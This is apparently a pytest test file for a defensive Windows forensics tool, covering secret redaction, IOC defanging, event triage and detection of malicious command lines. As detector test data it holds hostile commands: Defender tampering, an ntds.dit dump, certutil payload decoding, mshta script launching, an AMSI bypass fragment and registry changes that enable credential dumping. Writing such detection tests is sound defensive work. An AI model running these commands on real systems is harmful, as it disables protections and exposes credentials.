        "node[foo-Bearer tokNode88] app-token=HyphenTok88 helper-203.0.113.77-token=secretVal99.cmd secret=RealPass12"
    )
    cleaned = fd.sanitize_forensic_text(sample, redact_public_ips=True)
    assert fd.sanitize_forensic_text(cleaned, redact_public_ips=True) == cleaned
    for kept in (
        "non-secret=keepme",
        "non-token=safe",
        "non-password=keep",
        "non-auth=ok",
        "api-key read-only mode",
    ):
        assert kept in cleaned
    for leak in ("tokNode88", "HyphenTok88", "secretVal99", "RealPass12", "203.0.113.77"):
        assert leak not in cleaned
    assert "node[foo-Bearer [REDACTED]]" in cleaned
    assert "app-token=[REDACTED]" in cleaned
    assert "helper-[REDACTED-IP]-token=[REDACTED]" in cleaned
    assert "secret=[REDACTED]" in cleaned

    # 2. LOLBIN schemes defang/refang round-trip, IOC extraction & process_sentinel detection
    for uri in (
        "ms-cxh://signin.example.test",
        "ms-cxh-full://setup",
        "powershell:whoami",
        "jscript:eval(1)",
    ):
        defanged = fd.defang_indicator(uri)
        assert defanged != uri
        assert fd.refang_indicator(defanged) == uri
        flagged, reasons = ps.analyze_command_line(f"explorer.exe {uri}")
        assert flagged is True
        assert "lolbin_script_loader" in reasons

    iocs = fd.extract_iocs("Stage ms-cxh://evil.example/boot and ms-word://evil.example/doc", defang=True)
    assert len(iocs["urls"]) == 2

    flagged_tamper, reasons_tamper = ps.analyze_command_line(
        r'reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableIOAVProtection /d 1 /f'
    )
    assert flagged_tamper is True
    assert "defender_tamper" in reasons_tamper

    # 3. Event IDs 5010, 5012, 1117, and 4657 are cataloged and surfaced in triage alerts
    report = event_auditor.analyze_security_events(
        [
            {"Id": 5010, "TimeCreated": "2026-12-08T05:24:00", "Message": "Malware scanning disabled"},
            {"Id": 5012, "TimeCreated": "2026-12-08T05:24:01", "Message": "Virus scanning disabled"},
            {"Id": 1117, "TimeCreated": "2026-12-08T05:24:02", "Message": "Threat remediated"},
            {"Id": 4657, "TimeCreated": "2026-12-08T05:24:03", "Message": "Registry Run value modified"},
        ]
    )
    alert_ids = {a["event_id"]: a["severity"] for a in report["alerts"]}
    assert alert_ids[5010] == "CRITICAL"
    assert alert_ids[5012] == "CRITICAL"
    assert alert_ids[1117] == "HIGH"
    assert alert_ids[4657] == "MEDIUM"

    # 4. CLI --defang / --refang scrub URL credentials, tokens, and public IPs from echoed original
    defang_res = subprocess.run(
        [
            sys.executable,
            str(ROOT / "main.py"),
            "--defang",
            "https://admin:SecretPass99@203.0.113.55/login?token=ApiTok88",
            "--json",
        ],
        capture_output=True,
        text=True,
        encoding="utf-8",
        timeout=10,
    )
    assert defang_res.returncode == 0
    payload = json.loads(defang_res.stdout)
    for leak in ("SecretPass99", "ApiTok88", "203.0.113.55"):
        assert leak not in payload["original"]
    assert "SecretPass99" not in payload["defanged"]
    assert "ApiTok88" not in payload["defanged"]
    assert "[REDACTED-IP]" in payload["original"]
    assert "hxxps://" in payload["defanged"]


def test_cycle_494_ioc_secret_scrub_lolbins_ir_events_hardening_and_audit_md() -> None:
    import event_auditor as ea
    import file_defanger as fd
    import main
    import process_sentinel as ps
    import system_hardening as sh

    # 1. extract_iocs scrubs URL credentials/query secrets while preserving defanged domain/IP IOCs
    iocs = fd.extract_iocs(
        "Connect https://ops:Pass99@198.51.100.77/drop?api_key=TopSec88&token=ghp_Abcdef1234567890",
        defang=True,
    )
    assert len(iocs["urls"]) == 1
    u = iocs["urls"][0]
    for leaked in ("Pass99", "TopSec88", "ghp_Abcdef1234567890"):
        assert leaked not in u
    assert "198[.]51[.]100[.]77" in u
    assert "[REDACTED]" in u
    assert "non-auth=keep" in fd.sanitize_forensic_text("non-auth=keep auth=SecretAuthVal")
    assert "SecretAuthVal" not in fd.sanitize_forensic_text("non-auth=keep auth=SecretAuthVal")

    # 2. Expanded LOLBin decode/dump & Defender kill patterns + persistence AMSI escalation to HIGH
    for sample, expected in (
        ("certutil.exe -decode stage.b64 payload.exe", "lolbin_abuse"),
        (r"esentutl.exe /y C:\Windows\NTDS\ntds.dit /d C:\Temp\dump.dit", "lolbin_abuse"),
        ("mshta vbscript:Execute(\"CreateObject(\"\"WScript.Shell\"\").Run \"\"calc\"\"\")", "lolbin_abuse"),
        ("Stop-Service WinDefend -Force", "defender_tamper"),
        ("taskkill /f /im MsMpEng.exe", "defender_tamper"),
        ("Add-MpPreference -ExclusionIpAddress 198.51.100.5", "defender_tamper"),
    ):
        flagged, reasons = ps.analyze_command_line(sample)
        assert flagged is True and expected in reasons

    pers = ps.audit_persistence_records(
        [{"Name": "AmsiTask", "Location": r"Task:\Custom", "Command": "powershell -c [Ref].Assembly; amsiInitFailed"}]
    )
    assert pers["flagged_count"] == 1
    assert pers["entries"][0]["Severity"] == "HIGH"

    # 3. Critical DFIR Event IDs (5004, 1118, 1119, 4699, 4648, 7034)
    ev_report = ea.analyze_security_events(
        [
            {"Id": 5004, "TimeCreated": "2026-12-08T06:00:00", "Message": "RTP config changed"},
            {"Id": 1118, "TimeCreated": "2026-12-08T06:00:01", "Message": "Remediation failed"},
            {"Id": 1119, "TimeCreated": "2026-12-08T06:00:02", "Message": "Critical remediation failure"},
            {"Id": 4699, "TimeCreated": "2026-12-08T06:00:03", "Message": "Scheduled task deleted"},
            {"Id": 4648, "TimeCreated": "2026-12-08T06:00:04", "Message": "Explicit credential logon"},
            {"Id": 7034, "TimeCreated": "2026-12-08T06:00:05", "Message": "Service terminated unexpectedly"},
        ]
    )
    sevs = {a["event_id"]: a["severity"] for a in ev_report["alerts"]}
    assert sevs[5004] == "HIGH"
    assert sevs[1118] == "HIGH"
    assert sevs[1119] == "CRITICAL"
    assert sevs[4699] == "HIGH"
    assert sevs[4648] == "MEDIUM"
    assert sevs[7034] == "MEDIUM"

    # 4. PUAProtection & CredentialGuard checks in evaluate_defense_posture
    posture = sh.evaluate_defense_posture(
        {
            "AntivirusEnabled": True,
            "RealTimeProtection": True,
            "SignatureAgeDays": 1,
            "FirewallDomain": True,
            "FirewallPrivate": True,
            "FirewallPublic": True,
            "PuaProtection": False,
            "CredentialGuard": False,
        }
    )
    assert posture["hardening_score"] == 100
    rec_text = "\n".join(posture["recommendations"])
    assert "PUAProtection" in rec_text
    assert "LsaCfgFlags=1" in rec_text

    # 5. format_forensic_markdown renders nested audit_all security_events.ir_triage
    md = main.format_forensic_markdown(
        "Windows Forensics Audit Report",
        {
            "host_defense": posture,
            "security_events": {"status": "COMPLETED", "recent_failed_logons_count": 0, "ir_triage": ev_report},
        },
    )
    assert "## Event Triage Summary" in md
    assert "Event 1119" in md
    assert "Scheduled Task Deleted" in md


def test_cycle_517_query_secret_domain_firewall_and_defender_reg_checks(monkeypatch, capsys) -> None:
    import base64
    import file_defanger as fd
    import main
    import process_sentinel as ps
    import system_hardening as sh

    # 1. URL query secrets stop at '&' so safe query parameters remain intact
    scrubbed = fd.sanitize_forensic_text("https://example.org/cb?token=secVal99&next=dashboard&mode=readonly")
    assert "secVal99" not in scrubbed
    assert "token=[REDACTED]&next=dashboard&mode=readonly" in scrubbed
    assert "app-token=[REDACTED]&safe=1" in fd.sanitize_forensic_text("app-token=HyphenTok88&safe=1")

    # 2. firewall_all_active requires FirewallDomain=True as well as Private & Public, and CLI prints Domain status
    partial_fw = sh.evaluate_defense_posture(
        {
            "AntivirusEnabled": True,
            "RealTimeProtection": True,
            "SignatureAgeDays": 1,
            "FirewallDomain": False,
            "FirewallPrivate": True,
            "FirewallPublic": True,
        }
    )
    assert partial_fw["firewall_all_active"] is False

    monkeypatch.setattr(main, "audit_host_defense", lambda: partial_fw)
    monkeypatch.setattr(
        main,
        "audit_system_events",
        lambda: {"status": "COMPLETED", "recent_failed_logons_count": 0, "ir_triage": {"event_count": 0, "alerts": []}},
    )
    monkeypatch.setattr("sys.argv", ["main.py"])
    main.main()
    printed = capsys.readouterr().out
    assert "Domain: False, Private: True, Public: True" in printed

    # 3. Caret-escaped '=' in PowerShell -EncodedCommand plus PUAProtection/CFA/RunAsPPL/WDigest tamper detection
    payload = base64.b64encode("Write-Output 'hi'".encode("utf-16le")).decode("ascii")
    norm_caret = ps.normalize_obfuscated_command(f"powershell -enc^={payload}")
    assert f"-enc={payload}" in norm_caret
    decoded = ps.decode_encoded_powershell(norm_caret)
    assert "Write-Output 'hi'" in decoded

    for bad_cmd, expected_reason in (
        ("Set-MpPreference -PUAProtection Disabled", "defender_tamper"),
        ("Set-MpPreference -EnableControlledFolderAccess 0", "defender_tamper"),
        (r"reg add HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection /v PUAProtection /t REG_DWORD /d 0 /f", "defender_tamper"),
        (r"reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f", "lsass_credential_dump"),
        (r"reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 1 /f", "lsass_credential_dump"),
    ):
        flagged, reasons = ps.analyze_command_line(bad_cmd)
        assert flagged is True and expected_reason in reasons

    # Benign hardening commands must not trigger tamper/credential-dump alerts
    for safe_cmd in (
        "Set-MpPreference -PUAProtection Enabled",
        r"reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 1 /f",
        r"reg add HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest /v UseLogonCredential /t REG_DWORD /d 0 /f",
    ):
        flagged, reasons = ps.analyze_command_line(safe_cmd)
        assert "defender_tamper" not in reasons
        assert "lsass_credential_dump" not in reasons








